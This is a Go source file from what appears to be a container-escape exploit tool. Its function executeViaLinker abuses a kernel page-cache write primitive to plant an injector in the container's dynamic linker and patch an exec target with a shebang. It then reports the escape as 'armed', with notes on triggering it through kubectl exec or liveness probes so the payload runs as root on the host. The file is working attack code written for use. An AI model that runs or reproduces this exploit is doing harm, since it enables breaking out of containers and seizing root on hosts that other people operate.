package execmode

import (
	"context"
	"errors"
	"fmt"
	"path/filepath"
	"time"

	"page-cache-container-escape/internal/core"
	"page-cache-container-escape/internal/engine"
	"page-cache-container-escape/internal/injector"
	"page-cache-container-escape/internal/payload"
	"page-cache-container-escape/internal/targets"
	pccev1alpha1 "page-cache-container-escape/pkg/apis/pcce/v1alpha1"
)

// executeViaLinker implements the loader-assisted exec route:
// create/patch the container dynamic linker with the injector, patch the exec
// target with the /proc/self/exe shebang, then let the next runtime exec load
// the container linker and run the injector. This does not require a container
// restart, so a runtime-created linker placeholder in the container rootfs is
// sufficient even on Alpine/musl/distroless images.
func (m *Mode) executeViaLinker(ctx context.Context, req core.EscapeRequest, primitives *core.PrimitiveRegistry) (*pccev1alpha1.EscapeReport, error) {
	primitiveReq := req.Primitive
	if primitiveReq == "" {
		primitiveReq = "auto"
	}
	target := req.Target
	if target == "" {
		target = "/bin/sh"
	}
	resolved := target
	if r, err := filepath.EvalSymlinks(target); err == nil {
		resolved = r
	}
	targetDisplay := target
	if resolved != target {
		targetDisplay = target + " -> " + resolved
	}

	report := &pccev1alpha1.EscapeReport{
		TypeMeta: pccev1alpha1.NewTypeMeta(pccev1alpha1.KindEscapeReport),
		Spec: pccev1alpha1.EscapeSpec{
			Command:   "escape",
			Mode:      "exec",
			Primitive: primitiveReq,
			Target:    targetDisplay,
			Payload:   req.Command,
			Restore:   payload.RestoreLabel(req.AutoRestore),
			DryRun:    req.DryRun,
		},
	}
	steps := []pccev1alpha1.Step{
		{Index: 1, Total: 2, Title: "Patch container dynamic linker"},
		{Index: 2, Total: 2, Title: "Patch exec target"},
	}
	report.Status.Steps = steps

	sel, selErr := engine.SelectPrimitive(ctx, primitives, primitiveReq)
	report.Spec.Probes = engine.ProbeEntries(sel.Probes)
	if sel.Selected == nil {
		cause := "no page-cache write primitive is available"
		hint := "ensure the tls module is loaded on the host, or use a kernel affected by Copy Fail"
		var ee *core.ExitError
		if errors.As(selErr, &ee) {
			if ee.Message != "" {
				cause = ee.Message
			}
			if ee.Hint != "" {
				hint = ee.Hint
			}
		}
		markAllSkipped(report.Status.Steps)
		report.Status.State = "failed"
		report.Status.Cause = cause
		report.Status.Hint = hint
		if selErr == nil {
			selErr = &core.ExitError{Code: core.ExitPrimitive, Message: cause, Hint: hint}
		}
		return report, selErr
	}
	report.Spec.PrimitiveSelected = sel.Selected.Name()

	// Validate target before doing any writes.
	if err := targets.ValidateShebangTarget(resolved, len(payload.SelfShebang)); err != nil {
		cause := "exec target cannot hold the shebang patch"
		hint := "choose a larger --target binary readable by this user"
		report.Status.Steps[0].Status = "skipped"
		report.Status.Steps[1].Status = "failed"
		report.Status.Steps[1].Summary = fmt.Sprintf("cannot patch %s", resolved)
		report.Status.State = "failed"
		report.Status.FailedStep = 2
		report.Status.FailedTitle = report.Status.Steps[1].Title
		report.Status.Cause = cause
		report.Status.Hint = hint
		report.Status.Diagnostics = []string{err.Error()}
		return report, &core.ExitError{Code: core.ExitFailure, Message: cause, Hint: hint, Err: err}
	}

	bashPayload := payload.Bash(payload.Command(req.Command, req.AutoRestore))
	patchedInjector, patchErr := injector.PatchForPrimitive(sel.Selected.Name(), bashPayload)
	if patchErr != nil {
		markAllSkipped(report.Status.Steps)
		cause := "injector payload preparation failed"
		hint := fmt.Sprintf("verify the injector artifact for %s", injector.Platform())
		report.Status.State = "failed"
		report.Status.Cause = cause
		report.Status.Hint = hint
		report.Status.Diagnostics = []string{patchErr.Error()}
		return report, &core.ExitError{Code: core.ExitEnvironment, Message: cause, Hint: hint, Err: patchErr}
	}

	if req.DryRun {
		linkerReports := targets.InspectLinkerCandidates(len(patchedInjector))
		planned := "none"
		if r, ok := targets.FindUsableLinker(linkerReports); ok {
			planned = r.Path
		} else if r, ok := targets.FindPlaceholderCandidate(linkerReports); ok {
			planned = r.Path
		} else if len(targets.LinkerPaths) > 0 {
			planned = targets.LinkerPaths[0]
		}
		report.Spec.LinkerTarget = planned
		for i := range report.Status.Steps {
			report.Status.Steps[i].Status = "pending"
		}
		report.Status.State = "not executed"
		return report, nil
	}

	// Step 1: prepare container dynamic linker with the injector.
	start := time.Now()
	ensure, err := targets.EnsureLinker(len(patchedInjector))
	if err != nil {
		cause := "no usable dynamic linker target in the container"
		hint := "run as root or mount a writable volume at /lib64 so the link path can be created"
		report.Status.Steps[0].Status = "failed"
		report.Status.Steps[0].DurationMs = time.Since(start).Milliseconds()
		report.Status.Steps[1].Status = "skipped"
		report.Status.State = "failed"
		report.Status.FailedStep = 1
		report.Status.FailedTitle = report.Status.Steps[0].Title
		report.Status.Cause = cause
		report.Status.Hint = hint
		report.Status.Diagnostics = []string{err.Error()}
		return report, &core.ExitError{Code: core.ExitFailure, Message: cause, Hint: hint, Err: err}
	}
	report.Spec.LinkerTarget = ensure.Path
	if ensure.CreatedPlaceholder {
		report.Status.Warnings = append(report.Status.Warnings, fmt.Sprintf("created placeholder dynamic linker: %s", ensure.Path))
	}
	preferDirect := ensure.CreatedPlaceholder
	if !preferDirect {
		if persistent, _, _ := targets.PlaceholderPathPersistent(ensure.Path); persistent {
			preferDirect = true
		}
	}
	writeMode, err := engine.WriteInjectorFile(ctx, sel.Selected, ensure.Path, patchedInjector, preferDirect)
	if err != nil {
		cause, hint := engine.ClassifyWriteError(err, "dynamic linker")
		report.Status.Steps[0].Status = "failed"
		report.Status.Steps[0].DurationMs = time.Since(start).Milliseconds()
		report.Status.Steps[1].Status = "skipped"
		report.Status.State = "failed"
		report.Status.FailedStep = 1
		report.Status.FailedTitle = report.Status.Steps[0].Title
		report.Status.Cause = cause
		report.Status.Hint = hint
		report.Status.Diagnostics = []string{err.Error()}
		return report, &core.ExitError{Code: core.ExitFailure, Message: cause, Hint: hint, Err: err}
	}
	report.Status.Steps[0].Status = "succeeded"
	dest := ensure.Path + " page cache"
	if writeMode == "direct" {
		dest = ensure.Path
	}
	if ensure.CreatedPlaceholder {
		report.Status.Steps[0].Summary = fmt.Sprintf("created placeholder and wrote injector (%d bytes) to %s", len(patchedInjector), dest)
	} else {
		report.Status.Steps[0].Summary = fmt.Sprintf("wrote injector (%d bytes) to %s", len(patchedInjector), dest)
	}
	report.Status.Steps[0].DurationMs = time.Since(start).Milliseconds()
	report.Status.Steps[0].Details = map[string]any{
		"path":               ensure.Path,
		"bytesWritten":       len(patchedInjector),
		"createdPlaceholder": ensure.CreatedPlaceholder,
		"writeMode":          writeMode,
		"primitive":          sel.Selected.Name(),
	}

	// Step 2: patch exec target with the shebang.
	start = time.Now()
	if err := engine.WritePageCache(ctx, sel.Selected, resolved, 0, []byte(payload.SelfShebang)); err != nil {
		cause, hint := engine.ClassifyWriteError(err, "exec target")
		report.Status.Steps[1].Status = "failed"
		report.Status.Steps[1].DurationMs = time.Since(start).Milliseconds()
		report.Status.State = "failed"
		report.Status.FailedStep = 2
		report.Status.FailedTitle = report.Status.Steps[1].Title
		report.Status.Cause = cause
		report.Status.Hint = hint
		report.Status.Diagnostics = []string{err.Error()}
		return report, &core.ExitError{Code: core.ExitFailure, Message: cause, Hint: hint, Err: err}
	}
	report.Status.Steps[1].Status = "succeeded"
	report.Status.Steps[1].Summary = fmt.Sprintf("wrote shebang to %s page cache", resolved)
	report.Status.Steps[1].DurationMs = time.Since(start).Milliseconds()
	report.Status.Steps[1].Details = map[string]any{
		"path":         resolved,
		"bytesWritten": len(payload.SelfShebang),
		"content":      payload.SelfShebang,
	}

	report.Status.State = "armed"
	report.Status.Next = []string{
		"Trigger 1: the next runtime exec loads the injected linker and patches host runtime.",
		"Trigger 2: the next runtime invocation executes the payload as root.",
		"Trigger source: manual kubectl exec, or livenessProbe exec with timeoutSeconds >= 30.",
		"Warning: a default 1s exec-probe timeout can kill the injector mid-write.",
	}
	if req.AutoRestore {
		report.Status.Restore = "automatic via drop_caches after the payload runs."
	} else {
		report.Status.Restore = "manual; run echo 3 > /proc/sys/vm/drop_caches on the host after verification."
	}
	return report, nil
}

func markAllSkipped(steps []pccev1alpha1.Step) {
	for i := range steps {
		steps[i].Status = "skipped"
	}
}
